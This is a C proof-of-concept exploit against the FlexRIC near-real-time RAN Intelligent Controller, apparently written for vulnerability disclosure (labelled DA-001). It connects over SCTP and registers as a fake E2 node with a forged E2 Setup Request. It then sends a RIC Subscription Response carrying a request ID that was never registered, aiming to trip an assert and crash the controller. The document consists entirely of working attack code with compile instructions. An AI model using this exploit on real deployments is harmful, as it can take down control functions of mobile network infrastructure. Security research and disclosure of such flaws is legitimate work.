/* PoC: Forged RIC Subscription Response (unchecked_reference / DA-001)
 *
 * Connects as an E2 agent, completes E2 Setup, then sends a
 * RIC_SUBSCRIPTION_RESPONSE with a ric_req_id that was never
 * registered. The RIC's assert in stop_pending_event fires.
 *
 * Compile:
 *   gcc-10 -g -O0 -I$FLEXRIC/src/lib/e2ap/v2_03/ie/asn \
 *     forged_sub_response.c -o poc_forged_sub \
 *     $FLEXRIC/build/src/ric/libnear_ric.a -lsctp -lpthread -ldl -lm
 */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <arpa/inet.h>
#include <sys/socket.h>
#include <netinet/sctp.h>

#include "E2AP-PDU.h"
#include "InitiatingMessage.h"
#include "SuccessfulOutcome.h"
#include "ProtocolIE-Field.h"
#include "GlobalE2node-ID.h"
#include "GlobalE2node-gNB-ID.h"
#include "RANfunction-Item.h"
#include "RICaction-Admitted-Item.h"

#define TARGET_IP   "127.0.0.1"
#define TARGET_PORT 36421
#define E2AP_PPID   18

static int sctp_fd = -1;

static int do_connect(void)
{
    struct sockaddr_in addr;
    sctp_fd = socket(AF_INET, SOCK_STREAM, IPPROTO_SCTP);
    if (sctp_fd < 0) { perror("socket"); return -1; }

    memset(&addr, 0, sizeof(addr));
    addr.sin_family = AF_INET;
    addr.sin_port = htons(TARGET_PORT);
    inet_pton(AF_INET, TARGET_IP, &addr.sin_addr);

    if (connect(sctp_fd, (struct sockaddr *)&addr, sizeof(addr)) < 0) {
        perror("connect");
        close(sctp_fd);
        return -1;
    }
    return 0;
}

static int send_pdu(E2AP_PDU_t *pdu)
{
    uint8_t buf[8192];
    asn_enc_rval_t er = asn_encode_to_buffer(
        NULL, ATS_ALIGNED_BASIC_PER, &asn_DEF_E2AP_PDU, pdu, buf, sizeof(buf));
    if (er.encoded < 0) {
        fprintf(stderr, "[poc] Encode failed: %s\n",
                er.failed_type ? er.failed_type->name : "?");
        return -1;
    }
    int ret = sctp_sendmsg(sctp_fd, buf, (size_t)er.encoded,
                           NULL, 0, htonl(E2AP_PPID), 0, 0, 0, 0);
    if (ret < 0) { perror("sctp_sendmsg"); return -1; }
    printf("[poc] Sent %zd bytes\n", er.encoded);
    return ret;
}

static int recv_response(void)
{
    uint8_t buf[8192];
    struct sctp_sndrcvinfo sinfo;
    int flags = 0;
    int ret = sctp_recvmsg(sctp_fd, buf, sizeof(buf), NULL, NULL, &sinfo, &flags);
    return ret;
}

/* Step 1: E2 Setup Request with unique node ID (NB_ID=99) */
static int send_e2_setup(void)
{
    E2AP_PDU_t pdu;
    memset(&pdu, 0, sizeof(pdu));
    pdu.present = E2AP_PDU_PR_initiatingMessage;
    pdu.choice.initiatingMessage = calloc(1, sizeof(InitiatingMessage_t));
    InitiatingMessage_t *im = pdu.choice.initiatingMessage;
    im->procedureCode = 1;
    im->criticality = 0;
    im->value.present = InitiatingMessage__value_PR_E2setupRequest;
    E2setupRequest_t *req = &im->value.choice.E2setupRequest;

    /* TransactionID */
    E2setupRequestIEs_t *ie1 = calloc(1, sizeof(*ie1));
    ie1->id = 49;
    ie1->criticality = 0;
    ie1->value.present = E2setupRequestIEs__value_PR_TransactionID;
    ie1->value.choice.TransactionID = 7;
    ASN_SEQUENCE_ADD(&req->protocolIEs.list, ie1);

    /* GlobalE2node-ID: gNB, PLMN=505-01, NB_ID=99 */
    E2setupRequestIEs_t *ie2 = calloc(1, sizeof(*ie2));
    ie2->id = 3;
    ie2->criticality = 0;
    ie2->value.present = E2setupRequestIEs__value_PR_GlobalE2node_ID;
    GlobalE2node_ID_t *gid = &ie2->value.choice.GlobalE2node_ID;
    gid->present = GlobalE2node_ID_PR_gNB;
    gid->choice.gNB = calloc(1, sizeof(GlobalE2node_gNB_ID_t));

    gid->choice.gNB->global_gNB_ID.plmn_id.buf = calloc(3, 1);
    gid->choice.gNB->global_gNB_ID.plmn_id.size = 3;
    gid->choice.gNB->global_gNB_ID.plmn_id.buf[0] = 0x05;
    gid->choice.gNB->global_gNB_ID.plmn_id.buf[1] = 0xf5;
    gid->choice.gNB->global_gNB_ID.plmn_id.buf[2] = 0x01;

    gid->choice.gNB->global_gNB_ID.gnb_id.present = GNB_ID_Choice_PR_gnb_ID;
    gid->choice.gNB->global_gNB_ID.gnb_id.choice.gnb_ID.buf = calloc(4, 1);
    gid->choice.gNB->global_gNB_ID.gnb_id.choice.gnb_ID.size = 4;
    gid->choice.gNB->global_gNB_ID.gnb_id.choice.gnb_ID.bits_unused = 4;
    /* NB_ID=99 → 99 << 4 = 0x630 in last 12 bits */
    uint32_t nb = 99;
    gid->choice.gNB->global_gNB_ID.gnb_id.choice.gnb_ID.buf[0] = (nb >> 24) & 0xFF;
    gid->choice.gNB->global_gNB_ID.gnb_id.choice.gnb_ID.buf[1] = (nb >> 16) & 0xFF;
    gid->choice.gNB->global_gNB_ID.gnb_id.choice.gnb_ID.buf[2] = (nb >> 8) & 0xFF;
    gid->choice.gNB->global_gNB_ID.gnb_id.choice.gnb_ID.buf[3] = (nb << 4) & 0xF0;

    ASN_SEQUENCE_ADD(&req->protocolIEs.list, ie2);

    /* RANfunctions-List (one KPM entry) */
    E2setupRequestIEs_t *ie3 = calloc(1, sizeof(*ie3));
    ie3->id = 10;
    ie3->criticality = 0;
    ie3->value.present = E2setupRequestIEs__value_PR_RANfunctions_List;

    RANfunction_ItemIEs_t *rf = calloc(1, sizeof(*rf));
    rf->id = 8;
    rf->criticality = 0;
    rf->value.present = RANfunction_ItemIEs__value_PR_RANfunction_Item;
    rf->value.choice.RANfunction_Item.ranFunctionID = 148;
    rf->value.choice.RANfunction_Item.ranFunctionRevision = 0;

    const char *oid = "1.3.6.1.4.1.53148.1.2.2.2";
    rf->value.choice.RANfunction_Item.ranFunctionOID.buf = (uint8_t *)strdup(oid);
    rf->value.choice.RANfunction_Item.ranFunctionOID.size = strlen(oid);

    rf->value.choice.RANfunction_Item.ranFunctionDefinition.buf = calloc(1, 1);
    rf->value.choice.RANfunction_Item.ranFunctionDefinition.size = 1;

    ASN_SEQUENCE_ADD(&ie3->value.choice.RANfunctions_List.list, rf);
    ASN_SEQUENCE_ADD(&req->protocolIEs.list, ie3);

    printf("[poc] Sending E2 Setup Request (NB_ID=99)...\n");
    int ret = send_pdu(&pdu);
    ASN_STRUCT_FREE_CONTENTS_ONLY(asn_DEF_E2AP_PDU, &pdu);
    return ret > 0 ? 0 : -1;
}

/* Step 2: Forged RIC_SUBSCRIPTION_RESPONSE with non-existent ric_req_id */
static int send_forged_sub_response(void)
{
    E2AP_PDU_t pdu;
    memset(&pdu, 0, sizeof(pdu));
    pdu.present = E2AP_PDU_PR_successfulOutcome;
    pdu.choice.successfulOutcome = calloc(1, sizeof(SuccessfulOutcome_t));
    SuccessfulOutcome_t *so = pdu.choice.successfulOutcome;
    so->procedureCode = 8; /* RICsubscription */
    so->criticality = 0;
    so->value.present = SuccessfulOutcome__value_PR_RICsubscriptionResponse;
    RICsubscriptionResponse_t *resp = &so->value.choice.RICsubscriptionResponse;

    /* IE: RICrequestID (forged: ric_req_id=9999, instance=0) */
    RICsubscriptionResponse_IEs_t *ie1 = calloc(1, sizeof(*ie1));
    ie1->id = 29;
    ie1->criticality = 0;
    ie1->value.present = RICsubscriptionResponse_IEs__value_PR_RICrequestID;
    ie1->value.choice.RICrequestID.ricRequestorID = 9999;
    ie1->value.choice.RICrequestID.ricInstanceID = 0;
    ASN_SEQUENCE_ADD(&resp->protocolIEs.list, ie1);

    /* IE: RANfunctionID */
    RICsubscriptionResponse_IEs_t *ie2 = calloc(1, sizeof(*ie2));
    ie2->id = 5;
    ie2->criticality = 0;
    ie2->value.present = RICsubscriptionResponse_IEs__value_PR_RANfunctionID;
    ie2->value.choice.RANfunctionID = 148;
    ASN_SEQUENCE_ADD(&resp->protocolIEs.list, ie2);

    /* IE: RICaction-Admitted-List */
    RICsubscriptionResponse_IEs_t *ie3 = calloc(1, sizeof(*ie3));
    ie3->id = 17;
    ie3->criticality = 0;
    ie3->value.present = RICsubscriptionResponse_IEs__value_PR_RICaction_Admitted_List;

    RICaction_Admitted_ItemIEs_t *ai = calloc(1, sizeof(*ai));
    ai->id = 14;
    ai->criticality = 0;
    ai->value.present = RICaction_Admitted_ItemIEs__value_PR_RICaction_Admitted_Item;
    ai->value.choice.RICaction_Admitted_Item.ricActionID = 0;
    ASN_SEQUENCE_ADD(&ie3->value.choice.RICaction_Admitted_List.list, ai);
    ASN_SEQUENCE_ADD(&resp->protocolIEs.list, ie3);

    printf("[poc] Sending forged RIC Subscription Response (requestorID=9999)...\n");
    int ret = send_pdu(&pdu);
    ASN_STRUCT_FREE_CONTENTS_ONLY(asn_DEF_E2AP_PDU, &pdu);
    return ret > 0 ? 0 : -1;
}

int main(void)
{
    printf("[poc] Forged RIC Subscription Response (unchecked_reference)\n");

    if (do_connect() < 0) return 1;
    printf("[poc] Connected to RIC.\n");

    /* Register as E2 node */
    if (send_e2_setup() < 0) { close(sctp_fd); return 1; }
    usleep(1000000);
    int ret = recv_response();
    printf("[poc] E2 Setup Response: %d bytes\n", ret);
    if (ret <= 0) {
        printf("[poc] No E2 Setup Response — RIC may have rejected.\n");
        close(sctp_fd);
        return 1;
    }

    /* Send forged subscription response */
    if (send_forged_sub_response() < 0) { close(sctp_fd); return 1; }

    usleep(2000000);
    ret = recv_response();
    if (ret > 0) {
        printf("[poc] Got %d bytes (RIC still alive).\n", ret);
    } else {
        printf("[poc] No response (RIC likely crashed).\n");
    }

    close(sctp_fd);
    printf("[poc] Done.\n");
    return 0;
}
